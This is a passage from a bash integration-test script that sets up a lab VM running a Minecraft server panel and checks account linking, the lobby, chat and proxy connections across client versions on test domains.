  check "$player is given a code, and the panel takes it" gamer link "$player"
  comes_in "after the link" 240
  proxy_log

  say "the lobby"
  gamer leave
  check "the Owner turns the lobby on" gamer entry false useLobby=true acceptLobbyEula=true mode=lobby
  must "the lobby runs" felis wait lobby Running 600 || return
  [ ! -e "$LAB/client/game/mods/hmc-specifics.jar" ] || check "the client reaches its main menu for the lobby" gamer begin "$loader" "$version"
  gamer join "$loader" "$version" play.test
  must "$player lands in the lobby and stays" gamer inside "$player" lobby 240 || return
  began=$SECONDS
  gamer command "felis go alpha"
  comes_in "from the lobby" 240
  proxy_log
  gamer leave
}

# stayed PLAYER VERSION: the proxy saw no early end of the connection since the check of this version began.
stayed() {
  local seen="$OUT/velocity-$2.txt"
  root "$h" "k3s kubectl -n felis logs deploy/felis-velocity --since=$((SECONDS - began))s" > "$seen" 2>&1
  grep -a "$1" "$seen" | tail -n 12
  grep -aq "$1.* has connected" "$seen" && ! grep -aE "$1.*(has disconnected|disconnected with)" "$seen"
}

# group_clients VERSION... sends real clients without mods into the login space, which keeps them until they link their account.
group_clients() {
  local version player=LabAnna began
  mkdir -p "$LAB/none"
  gamer relay "$LAB_HOST" > "$OUT/relay.log" 2>&1 &
  background+=($!)
  must "create alpha" client make alpha paper 1.21.11 || return
  check "players must link their account" gamer entry true
  must "$player's account is ready" gamer install vanilla "$1" "$player" "$LAB/none" || return
  for version in "$@"; do
    gamer leave
    sleep 5
    began=$SECONDS
    must "a client $version sees its code and stays" gamer gate "$version" alpha.play.test || { stayed "$player" "$version"; continue; }
    check "the proxy kept the client $version" stayed "$player" "$version"
  done
  gamer leave
}

# group_chat SERVER CLIENT... lets a real client of each version enter a Paper server that has the default settings, and talk there.
group_chat() {
  local version player=LabAnna
  mkdir -p "$LAB/none"
  gamer relay "$LAB_HOST" > "$OUT/relay.log" 2>&1 &
  background+=($!)
  must "create alpha" client make alpha paper "$1" || return
  must "alpha starts" client up alpha || return
  must "$player's account is ready" gamer install fabric "$2" "$player" "$LAB/none" || return
  for version in "${@:2}"; do
    must "the client $version is ready" gamer equip fabric "$version" || continue
    [ ! -e "$LAB/client/game/mods/hmc-specifics.jar" ] || check "the client $version reaches its main menu" gamer begin fabric "$version"
    gamer join fabric "$version" alpha.play.test
    must "the client $version enters alpha and stays" gamer inside "$player" alpha 300 || continue
    check "the client $version can talk" gamer say "$player" alpha "hello from $version"
  done
  gamer leave
  console_of alpha
}

# group_lobby VERSION... sends real clients without mods into the lobby.
group_lobby() {
  local version kind player=LabAnna began
  mkdir -p "$LAB/none"
  check "the Owner turns the lobby on" gamer entry false useLobby=true acceptLobbyEula=true mode=lobby
  must "the lobby runs" felis wait lobby Running 600 || return
  must "$player's account is ready" gamer install vanilla "$1" "$player" "$LAB/none" || return
  for version in "$@"; do
    kind=fabric
    [[ "$version" =~ ^1\.([0-9]|1[0-3])(\.|$) ]] && kind=vanilla  # Fabric starts at 1.14
    must "the client $version is ready" gamer equip "$kind" "$version" || continue
    began=$SECONDS
    gamer join "$kind" "$version" play.test
    check "a client $version lands in the lobby and stays" gamer inside "$player" lobby 240
    stayed "$player" "$version" > /dev/null
    console_of lobby
  done
  gamer leave
}

platform() {
  local alpha="$LAB_HOST"
  [ "$group" != clients ] && [ "$group" != chat ] || alpha=127.0.0.2  # where gamer relay listens
  sudo tee -a /etc/hosts > /dev/null <<< "$LAB_HOST play.test console.play.test op.console.play.test beta.play.test
$alpha alpha.play.test"
  machine "$h" "$image" 11 "${memory:-8192}" 4 60G
  prepare_host "$h"
  use_host "$h"
  must "install" install_felis "$h" install-1 || return
  check "panel answers" panel_up 300
  must "first run" first_run install-1 || return
  check "set the domain" on "$h" 'sudo felis domain set -yes play.test || [ $? = 137 ]'  # the command says that the restart can end it
  export FELIS_BASE=https://op.console.play.test:30443
  check "panel at the new address" panel_up 420
  must "sign in at the new address" felis owner || return
  python3 "$HERE/software.py" accounts 8000 > "$OUT/accounts.log" 2>&1 &
  background+=($!)
  check "the lab's own client calculates as published" client selftest
  must "players of the lab's account server may enter by server name" client policy
}

if [ "$(type -t "group_$group")" != function ]; then
  check "a group named $group" false
else
  if [ "$group" = modded ]; then
    memory=10240
    export LAB_HEAP=2000M
    gamer mods "$3" "$4" "$LAB/mods" "${@:5}" > "$OUT/client-install.txt" 2>&1 &
    fetching=$!
  fi
  ! platform || "group_$group" "${@:3}"
  [ ! -e "$LAB/client/out/client.txt" ] || cp "$LAB/client/out/client.txt" "$OUT/"
fi
[ -z "${tunnel:-}" ] || kill "$tunnel" 2>/dev/null
[ "${#background[@]}" -eq 0 ] || kill "${background[@]}" 2>/dev/null
